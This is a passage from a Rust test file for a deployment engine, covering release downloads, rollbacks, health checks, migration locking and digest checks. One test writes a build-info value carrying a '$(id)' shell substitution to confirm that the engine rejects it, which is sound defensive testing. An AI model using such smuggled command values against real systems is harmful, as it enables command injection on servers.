        for _ in 0..times {
            let outcome = run_deploy(
                &plan,
                &lab.runner(),
                &FakeHealthChecker::always(200),
                &mut |event| match event {
                    StepEvent::BuiltWith(version) => reported.push(version),
                    StepEvent::Output { line, .. } => assert!(!line.text.contains("$(id)"), "{line:?}"),
                    _ => {}
                },
            )
            .await;
            assert!(matches!(outcome, DeployOutcome::Succeeded { .. }), "{outcome:?}");
        }
        reported
    };
    let write = |text: &'static [u8]| move |file: &Path| std::fs::write(file, text).unwrap();

    // The second deploy finds the release on the server and reads the same file.
    assert_eq!(deploy(&write(b"Go 1.27.1\n"), 2).await, ["Go 1.27.1", "Go 1.27.1"]);
    assert_eq!(deploy(&write(b"PHP 8.5.14"), 1).await, ["PHP 8.5.14"]);
    // An older workflow writes no file.
    assert!(deploy(&|_| {}, 1).await.is_empty());
    for text in [
        &b""[..],
        b"\nGo 1.27.1\n",
        b"Go 1.27.1 $(id)\n",
        b"Go 1.27.1\xff\n",
        b"nonsense\nsokmo:built_with=Go 1.27.1\n",
    ] {
        assert!(deploy(&write(text), 1).await.is_empty(), "{text:?} passed");
    }
    let elsewhere = lab.root.join("elsewhere");
    std::fs::write(&elsewhere, "Go 1.27.1\n").unwrap();
    let link = |file: &Path| std::os::unix::fs::symlink(&elsewhere, file).unwrap();
    assert!(deploy(&link, 1).await.is_empty());
}

#[tokio::test]
async fn real_scripts_roll_back_by_hand_to_a_kept_release() {
    let lab = Lab::new("manual");
    let runner = lab.runner();
    let health = FakeHealthChecker::always(200);
    for n in 1..=2 {
        let plan = lab.plan(Runtime::Rust, lab.artifact(&sha(n), Runtime::Rust, true), fast());
        assert!(matches!(
            run_deploy(&plan, &runner, &health, &mut |_| {}).await,
            DeployOutcome::Succeeded { .. }
        ));
    }
    let plan = RollbackPlan::new(&server("ubuntu"), lab.site(Runtime::Rust), &sha(1), fast()).unwrap();
    let outcome = run_rollback(&plan, &runner, &health, &mut |_| {}).await;
    assert_eq!(
        outcome,
        RollbackOutcome::Succeeded {
            sha: sha(1),
            previous: Some(sha(2))
        }
    );
    assert_eq!(lab.current(), format!("releases/{}", sha(1)));
    assert_eq!(lab.log().matches("migrate --force").count(), 2);

    let gone = RollbackPlan::new(&server("ubuntu"), lab.site(Runtime::Rust), &sha(9), fast()).unwrap();
    let outcome = run_rollback(&gone, &runner, &health, &mut |_| {}).await;
    assert!(
        matches!(
            outcome,
            RollbackOutcome::Failed {
                step: "switch",
                switched: false,
                ..
            }
        ),
        "{outcome:?}"
    );
    assert_eq!(lab.current(), format!("releases/{}", sha(1)));
}

#[tokio::test]
async fn real_scripts_work_when_connected_as_root() {
    let lab = Lab::new("root");
    let runner = lab.runner();
    let fast = fast();
    let first = lab.plan_as(
        "root",
        Runtime::Go,
        lab.artifact(&sha(1), Runtime::Go, true),
        fast.clone(),
    );
    let outcome = run_deploy(&first, &runner, &FakeHealthChecker::always(200), &mut |_| {}).await;
    assert!(matches!(outcome, DeployOutcome::Succeeded { .. }), "{outcome:?}");

    let second = lab.plan_as("root", Runtime::Go, lab.artifact(&sha(2), Runtime::Go, true), fast);
    let outcome = run_deploy(&second, &runner, &FakeHealthChecker::always(500), &mut |_| {}).await;
    assert!(
        matches!(&outcome, DeployOutcome::RolledBack { restored, .. } if *restored == sha(1)),
        "{outcome:?}"
    );
    assert_eq!(lab.current(), format!("releases/{}", sha(1)));

    let log = lab.log();
    // download, link, migrate, switch, restart (queue:restart), interrupt; twice; plus the first one's prune and the rollback's 3.
    assert_eq!(log.matches("runuser -u site_1").count(), 16, "{log}");
    assert!(!log.contains("sudo"));
    assert_eq!(log.matches("queue:restart").count(), 3);
}

// ---------------------------------------------------------------------------------------------
// Bugs found in review.
// ---------------------------------------------------------------------------------------------

/// Health checks 100 ms apart, for tests that run in real time.
fn fast() -> DeployOptions {
    DeployOptions {
        health_timeout: Duration::from_secs(1),
        health_interval: Duration::from_millis(100),
        ..DeployOptions::default()
    }
}

fn hidden_entries(dir: &Path) -> Vec<String> {
    std::fs::read_dir(dir)
        .unwrap()
        .map(|entry| entry.unwrap().file_name().to_string_lossy().into_owned())
        .filter(|name| name.starts_with('.'))
        .collect()
}

/// `queue:restart` stores a new restart signal. Sent after `systemctl restart`, it tells the worker
/// that just started on the new release to quit again; sent before, only the old worker sees it.
#[tokio::test]
async fn real_scripts_signal_go_workers_before_restarting_them() {
    let lab = Lab::new("qorder");
    let plan = lab.plan(Runtime::Go, lab.artifact(&sha(1), Runtime::Go, true), fast());
    let outcome = run_deploy(&plan, &lab.runner(), &FakeHealthChecker::always(200), &mut |_| {}).await;
    assert!(matches!(outcome, DeployOutcome::Succeeded { .. }), "{outcome:?}");
    let log = lab.log();
    let signal = log.find("queue:restart").expect("queue:restart ran");
    let restart = log.find("systemctl restart").expect("systemctl restart ran");
    assert!(signal < restart, "{log}");
}

/// Every worker instance restarts with the web unit, on deploy and on rollback; Go's
/// `queue:restart` is sent once, not once per worker.
#[tokio::test]
async fn deploys_and_rollbacks_restart_every_worker_instance() {
    let site = SiteTarget {
        workers: crate::target::Workers {
            count: 3,
            queues: vec!["high".into(), "default".into()],
            horizon: false,
        },
        ..site(Runtime::Go)
    };
    let plan = DeployPlan::new(&server("root"), site, release(NEW), DeployOptions::default()).unwrap();
    let restart = plan.command(keys::RESTART).unwrap();
    assert!(restart.script.contains(
        "\nsystemctl restart 'example-com-web.service' 'example-com-worker@1.service' \
         'example-com-worker@2.service' 'example-com-worker@3.service'\n"
    ));
    assert_eq!(restart.script.matches("queue:restart </dev/null").count(), 1);
    assert!(restart.display.contains("example-com-worker@3.service"));
    let rollback = plan.rollback_command(OLD).unwrap();
    // Before that it can wait for a switch that still runs.
    assert_eq!(rollback.timeout, crate::UNIT_RESTART_TIMEOUT + Duration::from_secs(50));
    assert!(rollback.script.contains("'example-com-worker@3.service'"));
    assert_eq!(rollback.script.matches("queue:restart </dev/null").count(), 1);
}

/// `schedule:interrupt` and Go's `queue:restart` only write a signal to the cache. They fail when
/// the cache keeps nothing (or its table is missing), which says nothing about the new release:
/// the units are restarted by systemd either way. A healthy release must not be rolled back.
#[tokio::test]
async fn real_scripts_keep_a_healthy_release_when_a_cache_signal_fails() {
    let lab = Lab::new("signals");
    let runner = lab.runner();
    let health = FakeHealthChecker::always(200);
    let first = lab.plan(Runtime::Go, lab.artifact(&sha(1), Runtime::Go, true), fast());
    assert!(matches!(
        run_deploy(&first, &runner, &health, &mut |_| {}).await,
        DeployOutcome::Succeeded { .. }
    ));

    std::fs::write(lab.root.join("fail-signals"), "").unwrap();
    let second = lab.plan(Runtime::Go, lab.artifact(&sha(2), Runtime::Go, true), fast());
    let mut events = Vec::new();
    let outcome = run_deploy(&second, &runner, &health, &mut |e| events.push(e)).await;
    assert_eq!(
        outcome,
        DeployOutcome::Succeeded {
            sha: sha(2),
            previous: Some(sha(1))
        },
        "{events:#?}"
    );
    assert_eq!(lab.current(), format!("releases/{}", sha(2)));
    // The failure is still shown.
    assert!(
        events
            .iter()
            .any(|e| matches!(e, StepEvent::Output { line, .. } if line.text.contains("keeps nothing"))),
        "{events:#?}"
    );
}

/// The switch printed `previous=` but the connection dropped before `switched`: `current` may
/// point at either release, so the engine must not claim it is unchanged. It puts the previous
/// release back, which is safe whichever way the rename went.
#[tokio::test(start_paused = true)]
async fn a_switch_cut_off_mid_rename_goes_back_to_a_known_release() {
    let runner = FakeRunner::new();
    runner.on_key(
        "deploy.switch",
        FakeResponse::exit(255).stdout(format!("sokmo:previous={OLD}")),
    );
    runner.on_key("deploy.rollback", FakeResponse::ok().stdout("sokmo:switched"));
    let outcome = run_deploy(
        &plan(Runtime::Rust),
        &runner,
        &FakeHealthChecker::always(200),
        &mut |_| {},
    )
    .await;
    assert!(
        matches!(&outcome, DeployOutcome::RolledBack { step: "switch", restored, .. } if restored == OLD),
        "{outcome:?}"
    );
    assert_eq!(runner.keys().last().map(String::as_str), Some("deploy.rollback"));
    assert!(!runner.keys().contains(&"deploy.restart".to_owned()));

    // A first deploy has nothing to go back to: `current` is unknown, not unchanged.
    let first = FakeRunner::new();
    first.on_key("deploy.switch", FakeResponse::exit(255).stdout("sokmo:previous="));
    let outcome = run_deploy(
        &plan(Runtime::Rust),
        &first,
        &FakeHealthChecker::always(200),
        &mut |_| {},
    )
    .await;
    assert!(
        matches!(
            outcome,
            DeployOutcome::Failed {
                step: "switch",
                live: LiveRelease::Unknown,
                ..
            }
        ),
        "{outcome:?}"
    );
}

/// A rollback that stops before it touches `current` leaves the new release live, and says so.
#[tokio::test(start_paused = true)]
async fn a_rollback_that_never_switched_reports_the_new_release_live() {
    let runner = fake_server();
    runner.on_key(
        "deploy.rollback",
        FakeResponse::exit(1).stderr("No space left on device"),
    );
    let outcome = run_deploy(
        &plan(Runtime::Rust),
        &runner,
        &FakeHealthChecker::always(503),
        &mut |_| {},
    )
    .await;
    assert!(
        matches!(
            outcome,
            DeployOutcome::Failed {
                live: LiveRelease::New,
                ..
            }
        ),
        "{outcome:?}"
    );
}

/// The panel can call a deploy failed while its migration goes on. The next one must not start beside it.
#[tokio::test]
async fn real_scripts_never_run_two_migrations_of_a_site_at_once() {
    let lab = Lab::new("two-migrations");
    let wait = lab.root.join("wait-migrate");
    std::fs::write(&wait, "").unwrap();
    let health = FakeHealthChecker::always(200);
    let deploy = |n: usize| {
        let plan = lab.plan(Runtime::Rust, lab.artifact(&sha(n), Runtime::Rust, true), fast());
        let (lab, health) = (&lab, &health);
        async move { run_deploy(&plan, &lab.runner(), health, &mut |_| {}).await }
    };
    let started = |n: usize| lab.log().contains(&format!("{} migrate --force", sha(n)));

    let others = async {
        until("the first migration", || started(1)).await;
        let others = [deploy(2).await, deploy(3).await];
        let kept = lab.releases();
        std::fs::remove_file(&wait).unwrap();
        (others, kept)
    };
    let both = async { tokio::join!(deploy(1), others) };
    let (first, (others, kept)) = tokio::time::timeout(Duration::from_secs(60), both)
        .await
        .unwrap_or_else(|_| panic!("{}", lab.log()));
    assert!(matches!(first, DeployOutcome::Succeeded { .. }), "{first:?}");
    for other in others {
        assert!(
            matches!(
                &other,
                DeployOutcome::Failed { step: "migrate", reason, live: LiveRelease::Unchanged, .. }
                    if reason.contains("Another command of this site is still running. Wait for it to finish, then try again.")
            ),
            "{other:?}"
        );
    }
    assert!(!started(2) && !started(3));
    assert_eq!(kept, [sha(1), sha(2), sha(3)], "the migration still needs its release");

    // The place is free as soon as the first one is over.
    let again = deploy(2).await;
    assert!(matches!(again, DeployOutcome::Succeeded { .. }), "{again:?}");
}

/// A switch goes on after its connection broke. The way back must not be over before it: it would put the
/// new release live again.
#[tokio::test]
async fn real_scripts_go_back_only_after_a_switch_without_a_connection() {
    let lab = Lab::new("late-switch");
    let runner = lab.runner();
    let health = FakeHealthChecker::always(200);
    let plan = |n: usize| lab.plan(Runtime::Rust, lab.artifact(&sha(n), Runtime::Rust, true), fast());
    for n in 1..=2 {
        let outcome = run_deploy(&plan(n), &runner, &health, &mut |_| {}).await;
        assert!(matches!(outcome, DeployOutcome::Succeeded { .. }), "{outcome:?}");
    }
    let step = PlannedStep {
        position: 1,
        key: keys::SWITCH,
        label: "",
        command: String::new(),
    };
    let run = |command: RemoteCommand| {
        let (runner, step) = (&runner, &step);
        async move { step::run_command(runner, &mut |_| {}, step, &command).await.result }
    };
    let manual = RollbackPlan::new(&server("ubuntu"), lab.site(Runtime::Rust), &sha(1), fast()).unwrap();
    for back in [
        plan(2).rollback_command(&sha(1)).unwrap(),
        manual.commands[0].clone(),
        plan(2).command(keys::SWITCH).unwrap().clone(),
    ] {
        let (slow, begun) = (lab.root.join("slow-switch"), lab.root.join("begun"));
        std::fs::write(&slow, "").unwrap();
        // The slow part of a switch, between reading `current` and changing it.
        write_exec(
            &lab.root.join("bin/touch"),
            &format!(
                "#!/bin/sh\ncase \"$1\" in */{}/*) : > '{}'; while [ -f '{}' ]; do sleep 0.05; done ;; esac\n",
                sha(3),
                begun.display(),
                slow.display()
            ),
        );
        let late = plan(3);
        for key in [keys::DOWNLOAD, keys::LINK_SHARED] {
            assert_eq!(run(late.command(key).unwrap().clone()).await, Ok(()));
        }
        let late = late.command(keys::SWITCH).unwrap().clone();
        let after = async {
            until("the switch", || begun.exists()).await;
            let end = async {
                tokio::time::sleep(Duration::from_millis(500)).await;
                std::fs::remove_file(&slow).unwrap();
            };
            tokio::join!(run(back.clone()), end).0
        };
        let ended = tokio::join!(run(late), after);
        assert_eq!(ended, (Ok(()), Ok(())), "{}", back.display);
        assert_ne!(lab.current(), format!("releases/{}", sha(3)), "{}", back.display);
        std::fs::remove_file(&begun).unwrap();
    }
}

async fn until(what: &str, done: impl Fn() -> bool) {
    for _ in 0..500 {
        if done() {
            return;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    panic!("{what} did not begin");
}

/// `current` pointed at a release someone deleted. There is nothing to roll back to, so the
/// deploy must not try (and then report `current` as unknown).
#[tokio::test]
async fn real_scripts_do_not_roll_back_to_a_deleted_release() {
    let lab = Lab::new("gone");
    let runner = lab.runner();
    let first = lab.plan(Runtime::Rust, lab.artifact(&sha(1), Runtime::Rust, true), fast());
    assert!(matches!(
        run_deploy(&first, &runner, &FakeHealthChecker::always(200), &mut |_| {}).await,
        DeployOutcome::Succeeded { .. }
    ));
    std::fs::remove_dir_all(lab.root.join("site/releases").join(sha(1))).unwrap();

    let second = lab.plan(Runtime::Rust, lab.artifact(&sha(2), Runtime::Rust, true), fast());
    let outcome = run_deploy(&second, &runner, &FakeHealthChecker::always(502), &mut |_| {}).await;
    assert!(
        matches!(
            outcome,
            DeployOutcome::Failed {
                step: "health_check",
                live: LiveRelease::New,
                ..
            }
        ),
        "{outcome:?}"
    );
    assert_eq!(lab.current(), format!("releases/{}", sha(2)));
}

/// A release whose binary is gone (a prune or a disk cleanup cut short) still has its marker.
/// Deploying that sha again must download it again, not reuse the broken copy forever.
#[tokio::test]
async fn real_scripts_download_again_when_a_kept_release_is_broken() {
    let lab = Lab::new("broken");
    let runner = lab.runner();
    let health = FakeHealthChecker::always(200);
    for n in 1..=2 {
        let plan = lab.plan(Runtime::Rust, lab.artifact(&sha(n), Runtime::Rust, true), fast());
        assert!(matches!(
            run_deploy(&plan, &runner, &health, &mut |_| {}).await,
            DeployOutcome::Succeeded { .. }
        ));
    }
    std::fs::remove_file(lab.root.join("site/releases").join(sha(1)).join("example-app")).unwrap();

    let again = lab.plan(Runtime::Rust, lab.artifact(&sha(1), Runtime::Rust, true), fast());
    let mut events = Vec::new();
    let outcome = run_deploy(&again, &runner, &health, &mut |e| events.push(e)).await;
    assert!(
        matches!(outcome, DeployOutcome::Succeeded { .. }),
        "{outcome:?} {events:#?}"
    );
    assert_eq!(lab.current(), format!("releases/{}", sha(1)));
    assert!(lab.root.join("site/current/example-app").is_file());
}

/// A migration can go on in a release that lost a file. It keeps the others.
#[tokio::test]
async fn real_scripts_replace_no_release_that_a_migration_still_uses() {
    let lab = Lab::new("broken-busy");
    let wait = lab.root.join("wait-migrate");
    std::fs::write(&wait, "").unwrap();
    let health = FakeHealthChecker::always(200);
    let deploy = || async {
        let plan = lab.plan(Runtime::Rust, lab.artifact(&sha(1), Runtime::Rust, true), fast());
        run_deploy(&plan, &lab.runner(), &health, &mut |_| {}).await
    };
    let release = lab.root.join("site/releases").join(sha(1));
    let again = async {
        until("the migration", || lab.log().contains("migrate --force")).await;
        std::fs::remove_file(release.join("example-app")).unwrap();
        std::fs::write(release.join("still-the-same"), "").unwrap();
        let again = deploy().await;
        let same = release.join("still-the-same").exists();
        std::fs::remove_file(&wait).unwrap();
        (again, same)
    };
    let (_, (refused, same)) = tokio::join!(deploy(), again);
    assert!(
        matches!(&refused, DeployOutcome::Failed { step: "download", reason, .. } if reason.contains("Another command of this site is still running.")),
        "{refused:?}"
    );
    assert!(same);
    assert_eq!(hidden_entries(&lab.root.join("site/releases")), Vec::<String>::new());
    let done = deploy().await;
    assert!(matches!(done, DeployOutcome::Succeeded { .. }), "{done:?}");
}

/// The prune deletes the marker first, so a prune that is cut short never leaves a release that
/// looks complete.
#[test]
fn the_prune_removes_the_marker_before_the_release() {
    let plan = plan(Runtime::Rust);
    let script = &plan.command("switch").unwrap().script;
    let marker = script.find("rm -f -- \"releases/$name/.sokmo-release\"").expect(script);
    let tree = script.find("rm -rf -- \"releases/$name\"").expect(script);
    assert!(marker < tree, "{script}");
}

/// A failed download must not leave its half-written `releases/.partial-<sha>/` behind: nothing
/// else ever deletes it, and each one can hold a whole artifact.
#[tokio::test]
async fn real_scripts_clean_up_a_failed_download() {
    let lab = Lab::new("partial");
    let runner = lab.runner();
    let health = FakeHealthChecker::always(200);
    let missing = Release {
        sha: sha(3),
        artifact_url: Some(format!("file://{}", lab.root.join("artifacts/nope.tar.gz").display())),
        build_id: None,
        artifact_sha256: None,
    };
    let plan = lab.plan(Runtime::Rust, missing, fast());
    assert!(matches!(
        run_deploy(&plan, &runner, &health, &mut |_| {}).await,
        DeployOutcome::Failed { step: "download", .. }
    ));
    let no_binary = lab.plan(Runtime::Rust, lab.artifact(&sha(4), Runtime::Rust, false), fast());
    assert!(matches!(
        run_deploy(&no_binary, &runner, &health, &mut |_| {}).await,
        DeployOutcome::Failed { step: "download", .. }
    ));
    assert_eq!(hidden_entries(&lab.root.join("site/releases")), Vec::<String>::new());
}

/// A release that answers once and then falls over (a crash loop that systemd keeps restarting)
/// is not healthy. A single `200` must not pass the deploy.
#[tokio::test(start_paused = true)]
async fn one_200_between_failures_is_not_healthy() {
    let runner = fake_server();
    let health = FakeHealthChecker::new([
        FakeHealth::Status(502),
        FakeHealth::Status(200),
        FakeHealth::Error("connection refused".into()),
    ]);
    let outcome = run_deploy(&plan(Runtime::Rust), &runner, &health, &mut |_| {}).await;
    let DeployOutcome::RolledBack {
        step, reason, restored, ..
    } = outcome.clone()
    else {
        panic!("expected a rollback, got {outcome:?}")
    };
    assert_eq!((step, restored.as_str()), ("health_check", OLD));
    assert!(reason.contains("did not stay up"), "{reason}");
    assert!(reason.contains("connection refused"), "{reason}");
}

#[test]
fn the_url_config_line_escapes_quotes_and_backslashes() {
    assert_eq!(
        curl_url_config(r#"https://x.test/a"b\c?sig=1"#),
        "url = \"https://x.test/a\\\"b\\\\c?sig=1\"\n"
    );
}

#[tokio::test]
async fn a_large_artifact_downloads_in_parallel_ranges_and_arrives_whole() {
    downloads_in_parts("ranges", 9, 32).await;
}

#[tokio::test]
async fn a_small_artifact_downloads_in_fewer_ranges() {
    downloads_in_parts("fewer-ranges", 3, 12).await;
}

async fn downloads_in_parts(name: &str, mebibytes: usize, parts: usize) {
    let lab = Lab::new(name);
    // curl over file:// takes byte ranges but sends no Content-Range, so this curl answers the
    // size probe as a storage server does and passes every other call to the real curl.
    let calls = lab.root.join("curl-calls");
    write_exec(
        &lab.root.join("bin/curl"),
        &format!(
            "#!/bin/sh\necho \"$*\" >> '{calls}'\nprobe=\nprev=\ncfg=\nfor a in \"$@\"; do\n  [ \"$a\" = --dump-header ] && probe=1\n  [ \"$prev\" = --config ] && cfg=$a\n  prev=$a\ndone\nif [ -n \"$probe\" ]; then\n  file=$(sed -n 's/^url = \"file:\\/\\/\\(.*\\)\"$/\\1/p' \"$cfg\")\n  printf 'HTTP/1.1 206 Partial Content\\r\\nContent-Range: bytes 0-0/%s\\r\\n\\r\\n' \"$(wc -c < \"$file\" | tr -d ' ')\"\n  exit 0\nfi\nexec /usr/bin/curl \"$@\"\n",
            calls = calls.display()
        ),
    );
    // Bytes that do not compress, so the artifact is as big as they are.
    let sha = sha(1);
    let big = lab.root.join("staging").join(&sha).join("public/build/big.bin");
    std::fs::create_dir_all(big.parent().unwrap()).unwrap();
    let mut state: u64 = 0x9E37_79B9_7F4A_7C15;
    let bytes: Vec<u8> = (0..mebibytes * 1024 * 1024)
        .map(|_| {
            state ^= state << 13;
            state ^= state >> 7;
            state ^= state << 17;
            (state >> 24) as u8
        })
        .collect();
    std::fs::write(&big, &bytes).unwrap();
    let release = lab.artifact(&sha, Runtime::Rust, true);

    let plan = lab.plan(Runtime::Rust, release, fast());
    let mut lines = Vec::new();
    let outcome = run_deploy(&plan, &lab.runner(), &FakeHealthChecker::always(200), &mut |e| {
        lines.push(e)
    })
    .await;

    assert!(matches!(outcome, DeployOutcome::Succeeded { .. }), "{lines:#?}");
    let arrived = std::fs::read(lab.root.join("site/releases").join(&sha).join("public/build/big.bin")).unwrap();
    assert!(arrived == bytes, "the parts join back into the same bytes");
    let calls = std::fs::read_to_string(&calls).unwrap();
    let ranges = calls.lines().filter(|call| call.contains("--range")).count();
    assert_eq!(ranges, 1 + parts, "one size probe and the parts:\n{calls}");
    assert!(
        !std::fs::read_dir(lab.root.join("site/releases"))
            .unwrap()
            .any(|entry| entry.unwrap().file_name().to_string_lossy().starts_with(".partial")),
        "no partial download or URL file is left behind"
    );
}

/// The SHA-256 of a file in lowercase hex, from the system's `shasum`.
fn file_sha256(path: &str) -> String {
    let out = std::process::Command::new("shasum")
        .args(["-a", "256"])
        .arg(path)
        .output()
        .unwrap();
    String::from_utf8(out.stdout)
        .unwrap()
        .split_whitespace()
        .next()
        .unwrap()
        .to_owned()
}

#[tokio::test]
async fn a_download_is_checked_against_the_recorded_sha256() {
    let lab = Lab::new("digest");
    let runner = lab.runner();
    let health = FakeHealthChecker::always(200);

    // The right digest: the release goes live.
    let mut release = lab.artifact(&sha(1), Runtime::Rust, true);
    let path = release
        .artifact_url
        .as_ref()
        .unwrap()
        .trim_start_matches("file://")
        .to_owned();
    release.artifact_sha256 = Some(file_sha256(&path));
    let plan = lab.plan(Runtime::Rust, release, fast());
    let mut lines = Vec::new();
    let outcome = run_deploy(&plan, &runner, &health, &mut |e| lines.push(e)).await;
    assert!(matches!(outcome, DeployOutcome::Succeeded { .. }), "{lines:#?}");

    // A digest that does not match: the deploy stops at the download and nothing changes.
    let mut release = lab.artifact(&sha(2), Runtime::Rust, true);
    release.artifact_sha256 = Some("0".repeat(64));
    let plan = lab.plan(Runtime::Rust, release, fast());
    let mut lines = Vec::new();
    let outcome = run_deploy(&plan, &runner, &health, &mut |e| lines.push(e)).await;
    assert!(!matches!(outcome, DeployOutcome::Succeeded { .. }), "{lines:#?}");
    assert!(
        format!("{lines:?}").contains("does not match the SHA-256 digest"),
        "{lines:#?}"
    );
    assert_eq!(lab.current(), format!("releases/{}", sha(1)));
}

#[test]
fn a_malformed_sha256_is_refused_when_planning() {
    let mut release = release(NEW);
    release.artifact_sha256 = Some("sha256:abc".into());
    assert!(
        DeployPlan::build(
            &server("ubuntu"),
            site(Runtime::Rust),
            release,
            DeployOptions::default(),
            false
        )
        .is_err()
    );
}

#[test]
fn restarting_waits_longer_than_a_worker_may_take_to_stop() {
    let plan = plan(Runtime::Rust);
    let restart = plan.command("restart").unwrap();
    let stop = Duration::from_secs(u64::from(crate::site::WORKER_STOP_SECS));
    assert!(restart.timeout > stop, "{:?} <= {stop:?}", restart.timeout);
}

#[test]
fn agent_restarts_through_the_helper_even_on_rollback() {
    let plan = DeployPlan::new(
        &server("sokmo"),
        site(Runtime::Go),
        release(NEW),
        DeployOptions::default(),
    )
    .unwrap();
    for command in [
        plan.command(keys::RESTART).unwrap(),
        &plan.rollback_command(OLD).unwrap(),
    ] {
        assert!(
            command
                .script
                .contains("sudo -n /usr/sbin/sokmo-agent unit 1 restart all")
        );
        assert!(command.script.contains("sudo -n -u site_1 /usr/bin/dash -c "));
        assert!(!command.script.contains("systemctl"));
    }
}

const HEALTHY: &str = include_str!("../diagnosis/healthy.json");

fn agent_plan() -> DeployPlan {
    DeployPlan::new(&server("sokmo"), site(Runtime::Rust), release(NEW), fast()).unwrap()
}

#[tokio::test(start_paused = true)]
async fn a_server_problem_leaves_the_new_release_in_place_without_logging_the_journal() {
    let runner = fake_server();
    runner.on_key(
        "site.diagnose",
        FakeResponse::ok().stdout(HEALTHY.replace("[]", r#"["secret: No space left on device"]"#)),
    );
    let mut events = vec![];
    let outcome = run_deploy(&agent_plan(), &runner, &FakeHealthChecker::always(503), &mut |e| {
        events.push(e)
    })
    .await;
    assert!(
        matches!(outcome, DeployOutcome::ServerProblem { live: LiveRelease::New, findings, .. } if findings[0].message == "The disk is full")
    );
    assert_eq!(finished(&events).last(), Some(&("rollback", StepStatus::Skipped)));
    assert!(
        events
            .iter()
            .any(|e| matches!(e, StepEvent::Output { line, .. } if line.text == "The disk is full"))
    );
    assert!(!format!("{events:?}").contains("secret"));
    assert!(
        runner
            .history()
            .last()
            .unwrap()
            .script
            .ends_with("sudo -n /usr/sbin/sokmo-agent site diagnose 1 --since 12345")
    );
}

#[tokio::test(start_paused = true)]
async fn an_app_crash_rolls_back_and_checks_the_restored_release() {
    let runner = fake_server();
    runner.on_key("deploy.restart", FakeResponse::exit(1));
    runner.on_key(
        "site.diagnose",
        FakeResponse::ok().stdout(HEALTHY.replacen("success", "oom-kill", 1)),
    );
    let health = FakeHealthChecker::always(200);
    let outcome = run_deploy(&agent_plan(), &runner, &health, &mut |_| {}).await;
    assert!(
        matches!(outcome, DeployOutcome::RolledBack {restored_healthy:true, cause:Cause::App(_),reason,..} if reason.contains("more memory than allowed"))
    );
    assert_eq!(health.requests().len(), 1);
    assert_eq!(runner.keys().last().unwrap(), "deploy.rollback");
}

#[tokio::test(start_paused = true)]
async fn a_failing_previous_release_gets_a_fresh_diagnosis() {
    let runner = fake_server();
    let calls = AtomicU32::new(0);
    runner.on(
        move |cmd| cmd.key == "site.diagnose" && calls.fetch_add(1, Ordering::Relaxed) == 0,
        FakeResponse::ok().stdout(HEALTHY),
    );
    runner.on_key(
        "site.diagnose",
        FakeResponse::ok().stdout(HEALTHY.replace("true", "false")),
    );
    let mut events = vec![];
    let outcome = run_deploy(&agent_plan(), &runner, &FakeHealthChecker::always(503), &mut |e| {
        events.push(e)
    })
    .await;
    assert!(
        matches!(outcome, DeployOutcome::RolledBack {restored_healthy:false, cause:Cause::Server(_),reason,..} if reason.contains(RESTORED_FAILED) && reason.contains("PostgreSQL is not running"))
    );
    assert_eq!(finished(&events).last(), Some(&("rollback", StepStatus::Failed)));
    assert!(
        events
            .iter()
            .any(|e| matches!(e, StepEvent::Output { line, .. } if line.text == "The new release answered 5xx"))
    );
    assert!(
        runner
            .keys()
            .ends_with(&["site.diagnose".into(), "deploy.rollback".into(), "site.diagnose".into()])
    );
}

#[tokio::test(start_paused = true)]
async fn a_running_previous_release_with_stale_failures_reports_only_the_health_path() {
    let runner = fake_server();
    let mut report: serde_json::Value = serde_json::from_str(HEALTHY).unwrap();
    report["web"]["Result"] = "exit-code".into();
    report["web"]["NRestarts"] = 5.into();
    let restored = report.to_string();
    report["web"]["ActiveState"] = "activating".into();
    report["web"]["SubState"] = "auto-restart".into();
    report["web"]["ExecMainStatus"] = 3.into();
    runner.on_script("--since 12345", FakeResponse::ok().stdout(report.to_string()));
    runner.on_key("site.diagnose", FakeResponse::ok().stdout(restored));

    let mut plan = agent_plan();
    plan.options.health_interval = plan.options.health_timeout;
    let health = FakeHealthChecker::new([FakeHealth::Status(502), FakeHealth::Status(404)]);
    let mut events = vec![];
    let outcome = run_deploy(&plan, &runner, &health, &mut |e| events.push(e)).await;
    let DeployOutcome::RolledBack {
        restored_healthy,
        cause,
        ..
    } = outcome
    else {
        panic!("expected rollback, got {outcome:?}");
    };
    assert!(!restored_healthy);
    assert_eq!(
        cause,
        Cause::App(vec![Finding {
            message: "/up answered 404".into(),
            action: "Check the site's health path and that the app serves it.".into(),
        }])
    );
    assert!(events.iter().any(|event| matches!(event, StepEvent::Output { line, .. }
        if line.text == "The new release crashed on start (exit status 3)")));
}

#[tokio::test(start_paused = true)]
async fn rollback_uses_the_last_http_answer_even_if_later_requests_time_out() {
    let runner = fake_server();
    runner.on_key("site.diagnose", FakeResponse::ok().stdout(HEALTHY));
    let mut site = site(Runtime::Rust);
    site.health_path = "/ready".into();
    let plan = RollbackPlan::new(&server("sokmo"), site, NEW, fast()).unwrap();
    let health = FakeHealthChecker::new([
        FakeHealth::Status(503),
        FakeHealth::Status(401),
        FakeHealth::Error("timed out".into()),
    ]);
    let outcome = run_rollback(&plan, &runner, &health, &mut |_| {}).await;
    assert!(matches!(outcome, RollbackOutcome::Failed {cause: Cause::App(items), ..}
        if items.len() == 1 && items[0].message == "/ready answered 401"));
}

#[tokio::test(start_paused = true)]
async fn a_crash_after_rollback_names_the_previous_release_and_takes_priority_over_a_404() {
    let runner = fake_server();
    let mut report: serde_json::Value = serde_json::from_str(HEALTHY).unwrap();
    report["web"]["ActiveState"] = "failed".into();
    report["web"]["SubState"] = "failed".into();
    report["web"]["Result"] = "signal".into();
    report["web"]["ExecMainStatus"] = 9.into();
    runner.on_key("site.diagnose", FakeResponse::ok().stdout(report.to_string()));
    let plan = RollbackPlan::new(&server("sokmo"), site(Runtime::Rust), NEW, fast()).unwrap();
    let outcome = run_rollback(&plan, &runner, &FakeHealthChecker::always(404), &mut |_| {}).await;
    assert!(matches!(outcome, RollbackOutcome::Failed {cause: Cause::App(items), ..}
        if items.len() == 1 && items[0].message == "The previous release was killed by signal 9"));
}

#[tokio::test(start_paused = true)]
async fn an_old_agent_or_invalid_json_cannot_stop_rollback() {
    for response in [
        FakeResponse::exit(1).stderr("Unknown operation"),
        FakeResponse::ok().stdout("{"),
    ] {
        let runner = fake_server();
        runner.on_key("deploy.restart", FakeResponse::exit(1));
        runner.on_key("site.diagnose", response);
        let outcome = run_deploy(&agent_plan(), &runner, &FakeHealthChecker::always(200), &mut |_| {}).await;
        assert!(matches!(
            outcome,
            DeployOutcome::RolledBack {
                restored_healthy: true,
                ..
            }
        ));
        assert_eq!(runner.keys().last().unwrap(), "deploy.rollback");
    }
}

#[tokio::test(start_paused = true)]
